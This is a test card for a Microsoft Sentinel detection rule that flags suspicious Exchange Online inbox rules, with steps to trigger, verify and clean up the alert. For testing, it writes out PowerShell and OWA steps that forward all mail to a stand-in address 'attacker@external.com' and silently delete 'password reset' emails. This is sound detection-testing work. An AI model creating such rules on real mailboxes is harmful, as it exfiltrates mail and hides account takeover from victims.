# Test Card: Suspicious Mailbox Forwarding Rule Created in Exchange Online

**Rule:** m365-phishing-mail-forwarding-rule.yaml
**MITRE ATT&CK:** T1114.003 - Email Collection: Email Forwarding Rule, T1564.008 - Hide Artifacts: Email Hiding Rules
**Severity:** High

## Objective

Validate that the rule detects creation of inbox rules that forward, redirect, or delete email in Exchange Online.

## Prerequisites

- Microsoft 365 E5 developer tenant with Exchange Online
- OfficeActivity logs flowing to Sentinel (Office 365 connector enabled)
- A test mailbox with Exchange Online licence

## Test Steps

**Option A: Outlook Web App (Manual)**

1. Sign in to Outlook Web App as the test user at `https://outlook.office.com`.

2. Navigate to **Settings > Mail > Rules > Add new rule**.

3. Create a forwarding rule:
   - Name: "TestForwardRule"
   - Condition: "Apply to all messages"
   - Action: "Forward to" > enter an external email address (e.g., attacker@external.com)

4. Save the rule.

**Option B: Exchange Online PowerShell**

```powershell
Connect-ExchangeOnline -UserPrincipalName admin@yourtenant.onmicrosoft.com

New-InboxRule -Mailbox testuser@yourtenant.onmicrosoft.com `
  -Name "TestForwardRule" `
  -ForwardTo "attacker@external.com" `
  -StopProcessingRules $false
```

**Option C: Create a Delete Rule**

```powershell
New-InboxRule -Mailbox testuser@yourtenant.onmicrosoft.com `
  -Name "TestDeleteRule" `
  -SubjectContainsWords "password reset" `
  -DeleteMessage $true
```

## Expected Result

- An alert fires within 1 hour with:
  - The mailbox owner (test user)
  - The rule name ("TestForwardRule")
  - The forwarding target ("attacker@external.com")
  - The suspicious action description
  - The source IP of the client that created the rule

## Verification in Sentinel

1. Navigate to **Microsoft Sentinel > Incidents**.
2. Look for an incident titled "Suspicious inbox rule 'TestForwardRule' created for [user]".
3. Open the incident and verify:
   - The Account entity maps to the mailbox owner.
   - The IP entity shows the client IP.
   - Custom details include the rule name, forwarding target, and action.
4. In Logs, query `OfficeActivity | where Operation == "New-InboxRule"` to confirm the raw event.

## Cleanup

```powershell
Connect-ExchangeOnline -UserPrincipalName admin@yourtenant.onmicrosoft.com

# Remove the test rules
Remove-InboxRule -Mailbox testuser@yourtenant.onmicrosoft.com -Identity "TestForwardRule" -Confirm:$false
Remove-InboxRule -Mailbox testuser@yourtenant.onmicrosoft.com -Identity "TestDeleteRule" -Confirm:$false -ErrorAction SilentlyContinue

Disconnect-ExchangeOnline -Confirm:$false
```
